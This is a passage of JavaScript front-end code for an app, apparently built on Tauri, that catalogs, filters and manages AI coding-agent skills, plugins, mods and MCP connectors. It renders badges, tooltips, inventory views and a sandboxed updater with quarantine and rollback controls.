    if (t === "connector") return { cls: "b-type-connector", icon: "type-connector.png", label: pt() ? "CONECTOR/MCP" : "CONNECTOR/MCP" };
    return { cls: "b-type-skill", icon: "type-skill.png", label: "SKILL" };
  }

  function typeBadgeHtml(it, large) {
    const m = typeBadgeMeta(it);
    const sz = large ? 16 : 14;
    return '<span class="sk-badge ' + m.cls + (large ? ' is-lg' : '') + '"><img src="assets/badges/' + m.icon + '" alt="" aria-hidden="true" width="' + sz + '" height="' + sz + '" class="sk-badge-ico" /><span>' + escHtml(m.label) + '</span></span>';
  }

  function typeBadgeSquareHtml(it) {
    const m = typeBadgeMeta(it);
    const tip = (pt() ? "Tipo: " : "Type: ") + m.label;
    return '<button type="button" class="sk-badge-sq ' + m.cls + ' js-tip-target" aria-label="' + escHtml(tip) + '" data-tip="' + escHtml(tip) + '"><img src="assets/badges/' + m.icon + '" alt="" aria-hidden="true" width="16" height="16" class="sk-badge-ico" /></button>';
  }

  function catIconFile(dom) {
    const k = dom || "uncategorized";
    return DOMAIN_LABELS[k] ? (k + ".png") : "uncategorized.png";
  }

  function catBadgeHtml(dom, large, prefix) {
    const k = DOMAIN_LABELS[dom] ? dom : "uncategorized";
    const sz = large ? 16 : 14;
    return '<span class="sk-badge b-cat-' + escHtml(k) + (large ? ' is-lg' : '') + '"><img src="assets/badges/' + escHtml(k) + '.png" alt="" aria-hidden="true" width="' + sz + '" height="' + sz + '" class="sk-badge-ico" /><span>' + escHtml((prefix || "") + domainLabel(k)) + '</span></span>';
  }

  function catBadgeSquareHtml(dom) {
    const k = DOMAIN_LABELS[dom] ? dom : "uncategorized";
    const tip = (pt() ? "Categoria: " : "Category: ") + domainLabel(k);
    return '<button type="button" class="sk-badge-sq b-cat-' + escHtml(k) + ' js-tip-target" aria-label="' + escHtml(tip) + '" data-tip="' + escHtml(tip) + '"><img src="assets/badges/' + escHtml(k) + '.png" alt="" aria-hidden="true" width="16" height="16" class="sk-badge-ico" /></button>';
  }

  function quarantineBadgeSquareHtml() {
    const tip = pt() ? "Quarentena: requer revisão antes de instalar" : "Quarantine: review required before install";
    return '<button type="button" class="sk-badge-sq tag-quar js-tip-target" aria-label="' + escHtml(tip) + '" data-tip="' + escHtml(tip) + '"><img src="assets/badges/ui-quarantine.png" alt="" aria-hidden="true" width="16" height="16" class="sk-badge-ico" /></button>';
  }

  function itemPrimaryIconSrc(it) {
    const dom = it.domain_category || "uncategorized";
    if (dom !== "uncategorized" && DOMAIN_LABELS[dom]) return "assets/badges/" + dom + ".png";
    return "assets/badges/" + typeBadgeMeta(it).icon;
  }

  const tipEl = document.getElementById("badgeTooltip");
  let activeTipTarget = null;
  function showBadgeTooltip(target) {
    if (!tipEl || !target) return;
    const text = target.getAttribute("data-tip");
    if (!text) return;
    activeTipTarget = target;
    tipEl.textContent = text;
    tipEl.hidden = false;
    const r = target.getBoundingClientRect();
    const tw = tipEl.offsetWidth || 140;
    const th = tipEl.offsetHeight || 28;
    const vw = document.documentElement.clientWidth;
    let left = r.left + (r.width / 2) - (tw / 2);
    left = Math.max(8, Math.min(left, vw - tw - 8));
    let top = r.top - th - 8;
    if (top < 8) top = r.bottom + 8;
    tipEl.style.left = Math.round(left) + "px";
    tipEl.style.top = Math.round(top) + "px";
  }
  function hideBadgeTooltip() {
    if (!tipEl) return;
    tipEl.hidden = true;
    activeTipTarget = null;
  }
  document.addEventListener("mouseover", function (ev) {
    const t = ev.target && ev.target.closest ? ev.target.closest(".js-tip-target") : null;
    if (t) showBadgeTooltip(t);
  });
  document.addEventListener("mouseout", function (ev) {
    const t = ev.target && ev.target.closest ? ev.target.closest(".js-tip-target") : null;
    if (t && (!ev.relatedTarget || !t.contains(ev.relatedTarget))) hideBadgeTooltip();
  });
  document.addEventListener("focusin", function (ev) {
    const t = ev.target && ev.target.closest ? ev.target.closest(".js-tip-target") : null;
    if (t) showBadgeTooltip(t);
  });
  document.addEventListener("focusout", function (ev) {
    const t = ev.target && ev.target.closest ? ev.target.closest(".js-tip-target") : null;
    if (t) hideBadgeTooltip();
  });
  document.addEventListener("click", function (ev) {
    const t = ev.target && ev.target.closest ? ev.target.closest(".sk-badge-sq.js-tip-target") : null;
    if (t) {
      ev.stopPropagation();
      if (activeTipTarget === t && !tipEl.hidden) hideBadgeTooltip();
      else showBadgeTooltip(t);
      return;
    }
    if (activeTipTarget && (!ev.target || !ev.target.closest || !ev.target.closest(".js-tip-target"))) {
      hideBadgeTooltip();
    }
  });
  document.addEventListener("scroll", hideBadgeTooltip, true);

  function itemCompatBadges(it) {
    if (it.compat_badges && it.compat_badges.length) return it.compat_badges;
    const c = it.cli_compat || [];
    if (c.indexOf("claude") !== -1 && c.indexOf("agy") !== -1 && c.indexOf("codex") !== -1 && c.indexOf("generic") !== -1) return ["TODOS"];
    const out = [];
    if (c.indexOf("claude") !== -1) out.push("CLAUDE");
    if (c.indexOf("agy") !== -1) out.push("AGY");
    if (c.indexOf("codex") !== -1) out.push("CODEX");
    if (c.indexOf("generic") !== -1) out.push("GENÉRICO");
    return out.length ? out : ["GENÉRICO"];
  }

  const DOMAIN_LABELS = {
    "websites-seo": { pt: "Sites e SEO", en: "Websites & SEO" },
    "frontend": { pt: "Front-end", en: "Front-end" },
    "design-ui": { pt: "Design e UI/UX", en: "Design & UI/UX" },
    "backend-api": { pt: "Back-end e APIs", en: "Back-end & APIs" },
    "database": { pt: "Banco de Dados", en: "Database" },
    "security": { pt: "Segurança", en: "Security" },
    "testing-qa": { pt: "Testes e QA", en: "Testing & QA" },
    "devops-cloud": { pt: "DevOps e Cloud", en: "DevOps & Cloud" },
    "data-analytics": { pt: "Dados e Analytics", en: "Data & Analytics" },
    "ai-ml": { pt: "IA e ML", en: "AI & ML" },
    "documentation": { pt: "Documentação", en: "Documentation" },
    "mobile": { pt: "Mobile", en: "Mobile" },
    "science-research": { pt: "Ciência e Pesquisa", en: "Science & Research" },
    "productivity-business": { pt: "Produtividade", en: "Productivity" },
    "uncategorized": { pt: "Não categorizado", en: "Uncategorized" }
  };

  function domainLabel(dom) {
    const k = dom || "uncategorized";
    const rec = DOMAIN_LABELS[k];
    if (rec) return pt() ? rec.pt : rec.en;
    return k;
  }

  function filterCatalogItems(catList, q) {
    const tagQ = (state.fTag || "").trim().toLowerCase();
    return catList.filter(function (it) {
      if (state.view !== "home" && it.tab !== state.view) return false;
      const dom = it.domain_category || "uncategorized";
      if (state.fCategory !== "all" && dom !== state.fCategory) return false;
      if (state.fSubcategory !== "all") {
        const subs = it.subcategories || [];
        if (subs.indexOf(state.fSubcategory) === -1) return false;
      }
      if (state.cli !== "all") {
        const clis = it.cli_compat || [];
        if (clis.indexOf(state.cli) === -1) return false;
      }
      const hasRisk = Boolean(it.quarantine_required || (it.risk_flags && it.risk_flags.length));
      if (state.fRisk === "clean" && hasRisk) return false;
      if (state.fRisk === "quarantine" && !hasRisk) return false;
      if (state.fConfidence !== "all") {
        const conf = it.classification_confidence === null || it.classification_confidence === undefined ? -1 : Number(it.classification_confidence);
        if (state.fConfidence === "high" && conf < 0.80) return false;
        if (state.fConfidence === "medium" && (conf < 0.60 || conf >= 0.80)) return false;
        if (state.fConfidence === "low" && (conf <= 0 || conf >= 0.60)) return false;
        if (state.fConfidence === "uncat" && dom !== "uncategorized") return false;
      }
      if (tagQ) {
        const tagsStr = (it.tags || []).join(" ").toLowerCase();
        if (tagsStr.indexOf(tagQ) === -1) return false;
      }
      if (q) {
        const hay = (it.name + " " + (it.short_desc_pt || "") + " " + (it.short_desc_en || "") + " " + (it.creator || "") + " " + (it.repo || "") + " " + dom + " " + (it.tags || []).join(" ") + " " + (it.subcategories || []).join(" ")).toLowerCase();
        if (hay.indexOf(q) === -1) return false;
      }
      return true;
    });
  }

  function hasActiveFilters() {
    return state.fCategory !== "all" || state.fSubcategory !== "all" || Boolean(state.fTag.trim()) || state.fRisk !== "all" || state.fConfidence !== "all";
  }

  function relationBadge(it) {
    const t = d();
    if (it.risk_flags && it.risk_flags.length) return { cls: "tag-quar", lbl: t.updStQuar, icon: "quarantine" };
    if (it.relation === "replaces") return { cls: "tag-wait", lbl: t.relReplaces + (it.relation_target || ""), icon: "replaces" };
    if (it.relation === "improves") return { cls: "tag-web", lbl: t.relImproves + (it.relation_target || ""), icon: "improves" };
    return { cls: "tag-ok", lbl: t.relAdds, icon: "adds" };
  }

  function fallbackCatalog() {
    return [
      {
        id: "cat-sk-domain", tab: "skills", data_origin: "real_github_verified", name: "domain-modeling", creator: "mattpocock",
        repo_url: "https://github.com/mattpocock/skills", short_desc_pt: "Estrutura entidades, glossario e ADRs de dominio.", short_desc_en: "Structures domain entities, glossary, and ADRs.",
        category: "be3", relation: "improves", relation_target: "domain-modeling", relation_reason_pt: "Mantem alinhamento de dominio.", relation_reason_en: "Keeps domain aligned.",
        cli_compat: ["claude", "agy", "codex", "generic"], github_stars: 359381, github_contributors: null, recent_activity_days: null, external_audit_status: null, collected_at: "2026-12-28",
        prerequisites: [], risk_flags: [], forks_grouped: [{ repo: "mattpocock/skills", is_canonical: true, basis: "Origem primaria." }],
        safe_guide_pt: null, safe_guide_en: null,
        score: { composite: 92.6, available_weight: 0.4, total_weight: 1.0, missing_signals_count: 3, note: "Dado ausente excluido do denominador.", components: [
          { metric: "Estrelas (log10)", source_group: "github", source_name: "GitHub API", weight: 0.4, value_present: true, raw_display: "359381", normalized_score: 92.6, collected_at: "2026-12-28" },
          { metric: "Auditoria externa", source_group: "external", source_name: "skills.sh", weight: 0.15, value_present: false, raw_display: "ausente", normalized_score: null, collected_at: "2026-12-28" }
        ] }
      },
      {
        id: "cat-sk-a11y", tab: "skills", data_origin: "flow_example", name: "a11y-wcag-strict", creator: "exemplo-de-fluxo",
        repo_url: "https://github.com/example/a11y-wcag-strict", short_desc_pt: "Exemplo de fluxo: substitui auditoria basica por checklist WCAG AA.", short_desc_en: "Flow example: replaces basic audit with strict WCAG AA checklist.",
        category: "fe2", relation: "replaces", relation_target: "revisao-design", relation_reason_pt: "Substitui arquivando com rollback.", relation_reason_en: "Replaces archiving with rollback.",
        cli_compat: ["claude", "agy", "codex"], github_stars: null, github_contributors: null, recent_activity_days: null, external_audit_status: null, collected_at: "dado ausente",
        prerequisites: [], risk_flags: [], forks_grouped: [], safe_guide_pt: null, safe_guide_en: null,
        score: { composite: null, available_weight: 0.0, total_weight: 1.0, missing_signals_count: 4, note: "Dado ausente nunca conta como zero.", components: [] }
      },
      {
        id: "cat-mod-filetree", tab: "mods", data_origin: "flow_example", name: "filetree-sidebar-mod", creator: "exemplo-de-fluxo",
        repo_url: "https://github.com/example/filetree-mod", short_desc_pt: "Mod sem formato padrao: guia seguro sem patch automatico.", short_desc_en: "Non-standard mod: safe guide without auto-patching.",
        category: "sec4", relation: "adds", relation_target: null, relation_reason_pt: "Guia seguro (D3).", relation_reason_en: "Safe guide (D3).",
        cli_compat: ["claude"], github_stars: null, github_contributors: null, recent_activity_days: null, external_audit_status: null, collected_at: "dado ausente",
        prerequisites: [], risk_flags: ["Mod sem formato padrao: patch automatico bloqueado na v1.0 (D3)."], forks_grouped: [],
        safe_guide_pt: "Guia seguro (v1.0): faca backup e aplique manualmente; sem patch automatico.", safe_guide_en: "Safe guide (v1.0): back up and apply manually; no auto-patch.",
        score: { composite: null, available_weight: 0.0, total_weight: 1.0, missing_signals_count: 4, note: "Dado ausente nunca conta como zero.", components: [] }
      },
      {
        id: "cat-mcp-chrome", tab: "connectors", data_origin: "local_detected", name: "chrome-devtools-mcp", creator: "ChromeDevTools",
        repo_url: "https://registry.modelcontextprotocol.io/v0/servers", short_desc_pt: "Conector MCP para cookies, a11y e LCP.", short_desc_en: "MCP connector for cookies, a11y, and LCP.",
        category: "be3", relation: "adds", relation_target: null, relation_reason_pt: "Pre-requisito para cookie-debugging.", relation_reason_en: "Prerequisite for cookie-debugging.",
        cli_compat: ["claude", "agy", "codex"], github_stars: null, github_contributors: null, recent_activity_days: null, external_audit_status: "registry_listed", collected_at: "2026-12-28",
        prerequisites: ["Chromium"], risk_flags: [], forks_grouped: [], safe_guide_pt: null, safe_guide_en: null,
        score: { composite: 70.0, available_weight: 0.15, total_weight: 1.0, missing_signals_count: 3, note: "Sinal externo separado do GitHub.", components: [] }
      }
    ];
  }

  function fmtEpoch(sec) {
    if (!sec) return "-";
    try { return new Date(sec * 1000).toLocaleString(state.lang); } catch (_) { return String(sec); }
  }

  function renderOtherView() {
    const root = document.getElementById("otherViewRoot");
    const t = d();
    const q = state.query.trim().toLowerCase();

    if (state.view === "inventory") {
      if (state.invSubTab === "sandbox") {
        const ov = state.updater;
        if (state.sandboxDetailId) {
          const it = ov.items.find(function (x) { return x.id === state.sandboxDetailId; });
          if (it) {
            const m = updStateMeta(it.status, it);
            const verBadge = it.restored_from_rollback
              ? t.updRestoredTpl.replace("{v}", it.current_version)
              : ("v" + it.current_version + (it.available_version && it.status !== "ignored_version" ? " -> v" + it.available_version : ""));
            root.innerHTML = '<div class="detail-panel">' +
              '<div><button type="button" class="btn" id="btnSbBack">← ' + escHtml(t.invBack) + '</button></div>' +
              '<div class="row-wrap"><h1 class="page-h1">' + escHtml(it.name) + '</h1><span class="' + m.cls + '">' + escHtml(m.lbl) + '</span><span class="tag-neutral mono">' + escHtml(verBadge) + '</span></div>' +
              '<p class="muted-note" style="margin:0;">' + escHtml(it.description) + '</p>' +
              '<div class="detail-box"><strong>' + escHtml(t.invSourceLbl) + '</strong><span class="mono">' + escHtml(it.origin) + '</span></div>' +
              (it.risk_reasons && it.risk_reasons.length ? '<div class="detail-box"><div class="row-wrap"><img src="assets/branding/skillupe-penguin-04.png" alt="" aria-hidden="true" width="32" height="32" class="mascot-inline" /><strong>' + escHtml(t.updStQuar) + '</strong></div>' + it.risk_reasons.map(function (r) { return '<span>• ' + escHtml(r) + '</span>'; }).join("") + '</div>' : '') +
              (it.diff_preview ? '<div class="detail-box"><strong>Diff</strong><pre class="code-preview">' + escHtml(it.diff_preview) + '</pre></div>' : '') +
              (it.last_error ? '<div class="detail-box"><span class="tag-quar">' + escHtml(it.last_error) + '</span></div>' : '') +
              (state.updaterMsg ? '<div class="detail-box"><span class="tag-ok">' + escHtml(state.updaterMsg) + '</span></div>' : '') +
              '<div class="row-wrap">' +
                (it.status === "quarantine" ? '<button type="button" class="btn-primary" id="btnSbApproveQuar">' + actIco("act-update", 16) + '<span>' + escHtml(t.updApproveQuar) + '</span></button><button type="button" class="btn" id="btnSbIgnore">' + escHtml(t.updIgnoreVer) + '</button>' : '') +
                (it.status === "update_available" ? '<button type="button" class="btn-primary" id="btnSbApply">' + actIco("act-update", 16) + '<span>' + escHtml(t.updApplyNow) + '</span></button><button type="button" class="btn" id="btnSbIgnore">' + escHtml(t.updIgnoreVer) + '</button>' : '') +
                (it.status === "in_use" ? '<button type="button" class="btn-primary" id="btnSbApplyInUse">' + actIco("act-update", 16) + '<span>' + escHtml(t.updApplyInUse) + '</span></button>' : '') +
                (it.status === "local_edit" ? '<button type="button" class="btn-primary" id="btnSbEditBackup">' + actIco("act-update", 16) + '<span>' + escHtml(t.updOptBackup) + '</span></button><button type="button" class="btn" id="btnSbEditDiscard">' + escHtml(t.updOptDiscard) + '</button><button type="button" class="btn" id="btnSbEditPin">' + escHtml(t.updOptPin) + '</button>' : '') +
                (it.snapshot_path ? '<button type="button" class="btn" id="btnSbRollback">' + actIco("act-rollback", 16) + '<span>' + escHtml(t.updRollback) + '</span></button>' : '') +
              '</div>' +
            '</div>';
            document.getElementById("btnSbBack").onclick = function () {
              const prevId = state.sbLastTriggerId;
              state.sandboxDetailId = null;
              state.updaterMsg = "";
              renderAll();
              const cardBtn = prevId ? findCardByDataId(".js-open-sb", prevId) : null;
              focusFirstAvailable([cardBtn, "#btnUpdCheckNow", "#tabInvSb"]);
            };
            const bind = function (id, fn) { const el = document.getElementById(id); if (el) el.onclick = fn; };
            bind("btnSbApproveQuar", async function () { await runUpdaterCmd("apply_sandbox_update", { skillId: it.id, approveQuarantine: true, forceEvenIfInUse: false }); });
            bind("btnSbApply", async function () { await runUpdaterCmd("apply_sandbox_update", { skillId: it.id, approveQuarantine: false, forceEvenIfInUse: false }); });
            bind("btnSbApplyInUse", async function () { await runUpdaterCmd("apply_sandbox_update", { skillId: it.id, approveQuarantine: false, forceEvenIfInUse: true }); });
            bind("btnSbIgnore", async function () { await runUpdaterCmd("ignore_sandbox_version", { skillId: it.id }); });
            bind("btnSbRollback", async function () { await runUpdaterCmd("rollback_sandbox_skill", { skillId: it.id }); });
            bind("btnSbEditBackup", async function () { await runUpdaterCmd("resolve_sandbox_local_edit", { skillId: it.id, choice: "backup_and_update" }); });
            bind("btnSbEditDiscard", async function () { await runUpdaterCmd("resolve_sandbox_local_edit", { skillId: it.id, choice: "discard_local_edit" }); });
            bind("btnSbEditPin", async function () { await runUpdaterCmd("resolve_sandbox_local_edit", { skillId: it.id, choice: "pin_as_local" }); });
            if (state.focusDetailBackOnce) {
              state.focusDetailBackOnce = false;
              document.getElementById("btnSbBack").focus();
            }
            return;
          }
        }

        const sbRows = ov.items.filter(function (it) {
          if (!q) return true;
          return (it.name + " " + it.origin + " " + it.description).toLowerCase().indexOf(q) !== -1;
        });
        root.innerHTML = '<div class="space-between">' +
            '<div class="row-wrap">' +
              '<h1 class="page-h1">' + escHtml(t.navInventory) + '</h1>' +
              '<button type="button" class="btn" id="tabInvReal" aria-pressed="false">' + escHtml(t.invTabReal.replace("{n}", String(state.inventory.total_entries))) + '</button>' +
              '<button type="button" class="btn" id="tabInvSb" aria-pressed="true">' + escHtml(t.invTabSandbox) + '</button>' +
            '</div>' +
            '<div class="row-wrap">' +
              '<label for="netModeSelect" class="sr-only">Rede</label>' +
              '<select id="netModeSelect" class="cli-select"><option value="online">Online</option><option value="offline">Offline</option><option value="rate_limit">Rate limit</option></select>' +
              '<button type="button" class="btn-primary" id="btnUpdCheckNow">' + actIco("act-update", 16) + '<span>' + escHtml(t.updCheckBtn) + '</span></button>' +
              '<button type="button" class="btn" id="btnUpdReset">' + actIco("act-rollback", 16) + '<span>' + escHtml(t.updResetBtn) + '</span></button>' +
            '</div>' +
          '</div>' +
          '<div class="detail-box"><span class="muted-note">' + escHtml(t.updSafeNote) + '</span><span class="mono muted-note" style="font-size:12px;">' + escHtml(t.updCacheTs + fmtEpoch(ov.last_checked_epoch)) + '</span>' + (state.updaterMsg ? '<span class="tag-ok" style="align-self:flex-start;">' + escHtml(state.updaterMsg) + '</span>' : '') + '</div>' +
          '<div class="card-grid">' + sbRows.map(function (it) {
            const m = updStateMeta(it.status, it);
            const isRisk = it.status === "quarantine" || it.status === "failed_safe";
            const icoFile = isRisk ? "ui-quarantine.png" : (it.status === "auto_ok" ? "ui-verified.png" : "nav-inventory.png");
            const shortDesc = it.description.length > 96 ? it.description.slice(0, 93).trim() + "..." : it.description;
            return '<article class="catalog-card' + (isRisk ? ' is-risk' : '') + '">' +
              '<button type="button" class="card-main-btn js-open-sb" data-id="' + escHtml(it.id) + '">' +
                '<div class="node-head" style="width:100%;align-items:center;">' +
                  '<span class="card-icon-lg" aria-hidden="true"><img src="assets/badges/' + icoFile + '" alt="" aria-hidden="true" width="28" height="28" class="card-badge-ico" /></span>' +
                  '<div style="min-width:0;flex:1;display:flex;flex-direction:column;gap:4px;">' +
                    '<strong class="mono" style="overflow-wrap:anywhere;">' + escHtml(it.name) + '</strong>' +
                    '<span class="' + m.cls + '" style="align-self:flex-start;">' + escHtml(m.lbl) + '</span>' +
                  '</div>' +
                '</div>' +
                '<span style="font-size:12.5px;color:var(--text-primary);">' + escHtml(shortDesc) + '</span>' +
                '<span class="muted-note mono">' + escHtml(it.origin) + '</span>' +
              '</button>' +
              '<div class="card-badge-footer">' +
                compatBadgesSquareHtml(clisToBadges(it.clis)) +
                typeBadgeSquareHtml({ item_type: "skill" }) +
                (isRisk ? quarantineBadgeSquareHtml() : '') +
              '</div>' +
            '</article>';
          }).join("") + '</div>';
        document.getElementById("netModeSelect").value = ov.network_mode;
        document.getElementById("netModeSelect").onchange = async function () {
          if (hasTauri()) state.updater = await window.__TAURI__.core.invoke("set_sandbox_network_mode", { mode: this.value });
          else state.updater.network_mode = this.value;
          renderAll();
        };
        document.getElementById("tabInvReal").onclick = function () { state.invSubTab = "real"; state.sandboxDetailId = null; renderAll(); };
        document.getElementById("btnUpdCheckNow").onclick = async function () { await runUpdaterCmd("check_sandbox_updates", { autoApplyClean: true }); };
        document.getElementById("btnUpdReset").onclick = async function () {
          if (hasTauri()) state.updater = await window.__TAURI__.core.invoke("reset_updater_sandbox");
          state.updaterMsg = pt() ? "Sandbox resetado." : "Sandbox reset.";
          renderAll();
        };
        document.querySelectorAll(".js-open-sb").forEach(function (b) {
          b.onclick = function () {
            state.sbLastTriggerId = b.getAttribute("data-id");
            state.sandboxDetailId = state.sbLastTriggerId;
            state.updaterMsg = "";
            state.focusDetailBackOnce = true;
            renderAll();
          };
        });
        return;
      }

      if (state.invDetailIdx !== null && state.inventory.entries[state.invDetailIdx]) {
        const it = state.inventory.entries[state.invDetailIdx];
        const badgeCls = it.is_local ? "tag-neutral" : "tag-ok";
        const badgeLbl = it.is_local ? t.invStLocal : t.invStTracked;
        root.innerHTML = '<div class="detail-panel">' +
          '<div><button type="button" class="btn" id="btnInvBack">← ' + escHtml(t.invBack) + '</button></div>' +
          '<div class="row-wrap"><h1 class="page-h1">' + escHtml(it.name) + '</h1><span class="' + badgeCls + '">' + escHtml(badgeLbl) + '</span>' + (it.separate_copy ? '<span class="tag-wait">' + escHtml(t.invStHomonym) + '</span>' : '') + '</div>' +
          '<p class="muted-note" style="margin:0;">' + escHtml(it.description) + '</p>' +
          '<div class="detail-box"><strong>' + escHtml(t.invSourceLbl) + '</strong><span class="mono">' + escHtml(it.source) + '</span></div>' +
          '<div class="detail-box"><strong>' + escHtml(t.invClisLbl) + '</strong><span>' + escHtml(it.clis.join(", ")) + '</span></div>' +
          '<div class="detail-box"><strong>' + escHtml(t.invRealPathLbl) + '</strong><span class="mono" style="overflow-wrap:anywhere;">' + escHtml(it.real_path) + '</span></div>' +
          '<div class="detail-box"><strong>' + escHtml(t.invViaLbl) + '</strong><span class="mono" style="overflow-wrap:anywhere;">' + escHtml(it.scanned_via.join(", ")) + '</span></div>' +
          (it.target_in_excluded_root ? '<div class="detail-box"><span class="tag-wait">' + escHtml(t.invExclNote) + '</span></div>' : '') +
        '</div>';
        document.getElementById("btnInvBack").onclick = function () {
          const tr = state.invLastTrigger;
          state.invDetailIdx = null;
          renderOtherView();
          const el = tr ? document.getElementById(tr) : null;
          focusFirstAvailable([el, "#tabInvReal", "#btnRescanInv"]);
        };
        if (state.focusDetailBackOnce) {
          state.focusDetailBackOnce = false;
          document.getElementById("btnInvBack").focus();
        }
        return;
      }

      const rows = state.inventory.entries.map(function (item, idx) { return { item: item, idx: idx }; }).filter(function (p) {
        if (!q) return true;
        return (p.item.name + " " + p.item.source + " " + p.item.description + " " + p.item.clis.join(" ")).toLowerCase().indexOf(q) !== -1;
      });
      const rootsList = state.inventory.scanned_roots.map(function (r) {
        return r.display_path + " (" + (r.exists ? r.entries_found : (pt() ? "ausente" : "missing")) + ")";
      }).join(" · ");
      const exclList = state.inventory.excluded_roots.join(", ");

      root.innerHTML = '<div class="space-between">' +
          '<div class="row-wrap">' +
            '<h1 class="page-h1">' + escHtml(t.navInventory) + ' (' + rows.length + ')</h1>' +
            '<button type="button" class="btn" id="tabInvReal" aria-pressed="true">' + escHtml(t.invTabReal.replace("{n}", String(state.inventory.total_entries))) + '</button>' +
            '<button type="button" class="btn" id="tabInvSb" aria-pressed="false">' + escHtml(t.invTabSandbox) + '</button>' +
          '</div>' +
          '<button type="button" class="btn" id="btnRescanInv">' + actIco("act-update", 16) + '<span>' + escHtml(t.invRescan) + '</span></button>' +
        '</div>' +
        '<details class="roots-details"><summary>' + escHtml(t.invRootsSummaryTpl.replace("{n}", String(state.inventory.scanned_roots.length)).replace("{ms}", String(state.inventory.scan_duration_ms))) + '</summary>' +
          '<p style="margin:6px 0 0;"><strong>' + (pt() ? 'Raízes varridas:' : 'Scanned roots:') + '</strong> ' + escHtml(rootsList) + '</p>' +
          '<p style="margin:4px 0 0;"><strong>' + (pt() ? 'Raízes excluídas da varredura recursiva:' : 'Excluded from recursive scan:') + '</strong> ' + escHtml(exclList) + '</p>' +
        '</details>' +
        '<div class="card-grid">' + rows.map(function (p) {
          const it = p.item;
          const badgeCls = it.is_local ? "tag-neutral" : "tag-ok";
          const badgeLbl = it.is_local ? t.invStLocal : t.invStTracked;
          const icoFile = it.is_local ? "nav-inventory.png" : "ui-verified.png";
          const shortDesc = it.description.length > 96 ? it.description.slice(0, 93).trim() + "..." : it.description;
          const homContext = it.separate_copy ? (" · " + it.real_path.split("/").slice(0, 3).join("/")) : "";
          return '<article class="catalog-card">' +
            '<button type="button" class="card-main-btn js-open-inv-card" id="invCard-' + p.idx + '" data-idx="' + p.idx + '">' +
              '<div class="node-head" style="width:100%;align-items:center;">' +
                '<span class="card-icon-lg" aria-hidden="true"><img src="assets/badges/' + icoFile + '" alt="" aria-hidden="true" width="28" height="28" class="card-badge-ico" /></span>' +
                '<div style="min-width:0;flex:1;display:flex;flex-direction:column;gap:4px;">' +
                  '<strong class="mono" style="overflow-wrap:anywhere;">' + escHtml(it.name) + '</strong>' +
                  '<div class="row-wrap"><span class="' + badgeCls + '">' + escHtml(badgeLbl) + '</span>' + (it.separate_copy ? '<span class="tag-wait">' + escHtml(t.invStHomonym) + '</span>' : '') + '</div>' +
                '</div>' +
              '</div>' +
              '<span style="font-size:12.5px;color:var(--text-primary);">' + escHtml(shortDesc) + '</span>' +
              '<span class="muted-note mono">' + escHtml(it.source + homContext) + '</span>' +
            '</button>' +
            '<div class="card-badge-footer">' +
              compatBadgesSquareHtml(clisToBadges(it.clis)) +
              typeBadgeSquareHtml({ item_type: "skill" }) +
            '</div>' +
          '</article>';
        }).join("") + '</div>';

      document.getElementById("btnRescanInv").onclick = function () { loadFromTauri(); };
      document.getElementById("tabInvSb").onclick = function () { state.invSubTab = "sandbox"; state.invDetailIdx = null; renderAll(); };
      document.querySelectorAll(".js-open-inv-card").forEach(function (b) {
        b.onclick = function () {
          state.invLastTrigger = b.id;
          state.invDetailIdx = Number(b.getAttribute("data-idx"));
          state.focusDetailBackOnce = true;
          renderOtherView();
        };
      });
      return;
    }

    // EXPLORAR (Destaques + 4 Abas: Skills, Plugins, Mods, Conectores) - PASSE VISUAL + SNAPSHOT ETAPA 5
    if (["home", "skills", "plugins", "mods", "connectors"].indexOf(state.view) !== -1) {
      const catList = state.catalog.length ? state.catalog : fallbackCatalog();
      const usingRustPaged = hasTauri();
      const usingFull = Boolean(hasTauri() && state.useFullCatalog && state.fullCatalogStatus && state.fullCatalogStatus.installed);
      if (state.catalogDetailId) {
        const it = (state.fullCatalogDetailItem && state.fullCatalogDetailItem.id === state.catalogDetailId)
          ? state.fullCatalogDetailItem
          : catList.find(function (x) { return x.id === state.catalogDetailId; });
        if (it) {
          const rel = relationBadge(it);
          const inQ = state.queue.items.some(function (x) { return x.id === it.id; });
          const sc = it.score || { composite: null, components: [], note: "" };
          const cliNames = { claude: "Claude Code", agy: "Antigravity", codex: "Codex", generic: ".agents/skills" };
          const metricCards = [
            { icon: "star", lbl: pt() ? "Estrelas (GitHub)" : "Stars (GitHub)", val: it.github_stars !== null && it.github_stars !== undefined ? fmtNum(it.github_stars) : null, weight: "40%", grp: "GitHub" },
            { icon: "contributors", lbl: pt() ? "Contribuidores" : "Contributors", val: it.github_contributors !== null && it.github_contributors !== undefined ? fmtNum(it.github_contributors) : null, weight: "25%", grp: "GitHub" },
            { icon: "activity", lbl: pt() ? "Atividade recente" : "Recent activity", val: it.recent_activity_days !== null && it.recent_activity_days !== undefined ? (it.recent_activity_days + "d") : null, weight: "20%", grp: "GitHub" },
            { icon: "audit", lbl: pt() ? "Auditoria externa" : "External audit", val: it.external_audit_status || null, weight: "15%", grp: pt() ? "Externa" : "External" }
          ];
          root.innerHTML = '<div class="detail-panel">' +
            '<div><button type="button" class="btn" id="btnCatBack">← ' + escHtml(pt() ? "Voltar" : "Back") + '</button></div>' +
            '<div class="row-wrap">' +
              '<img src="' + escHtml(itemPrimaryIconSrc(it)) + '" alt="" aria-hidden="true" width="36" height="36" class="detail-badge-ico" />' +
              '<h1 class="page-h1">' + escHtml(it.name) + '</h1>' +
              typeBadgeHtml(it, true) +
              catBadgeHtml(it.domain_category || "uncategorized", true) +
              '<span class="' + rel.cls + '">' + uiIcon(rel.icon, 14) + ' ' + escHtml(rel.lbl) + '</span>' +
              (it.quarantine_required || (it.risk_flags && it.risk_flags.length) ? '<span class="tag-quar">' + uiIcon("quarantine", 14) + ' ' + escHtml(pt() ? "Quarentena" : "Quarantine") + '</span>' : '') +
              (it.data_origin === "real_github_verified" || it.data_origin === "mcp_registry_verified" ? '<span class="tag-ok">' + uiIcon("verified", 14) + ' ' + escHtml(originTagLabel(it.data_origin)) + '</span>' : '<span class="tag-neutral">' + escHtml(originTagLabel(it.data_origin)) + '</span>') +
            '</div>' +
            '<p class="muted-note" style="margin:0;">' + escHtml(pt() ? it.short_desc_pt : it.short_desc_en) + '</p>' +
            '<div class="detail-box">' +
              '<strong>' + escHtml(pt() ? "Classificação auditável" : "Auditable classification") + '</strong>' +
              '<div class="badge-row">' +
                catBadgeHtml(it.domain_category || "uncategorized", true, pt() ? "Principal: " : "Primary: ") +
                (it.secondary_categories && it.secondary_categories.length ? it.secondary_categories.map(function (sc2) { return catBadgeHtml(sc2, false, pt() ? "Secundária: " : "Secondary: "); }).join("") : '') +
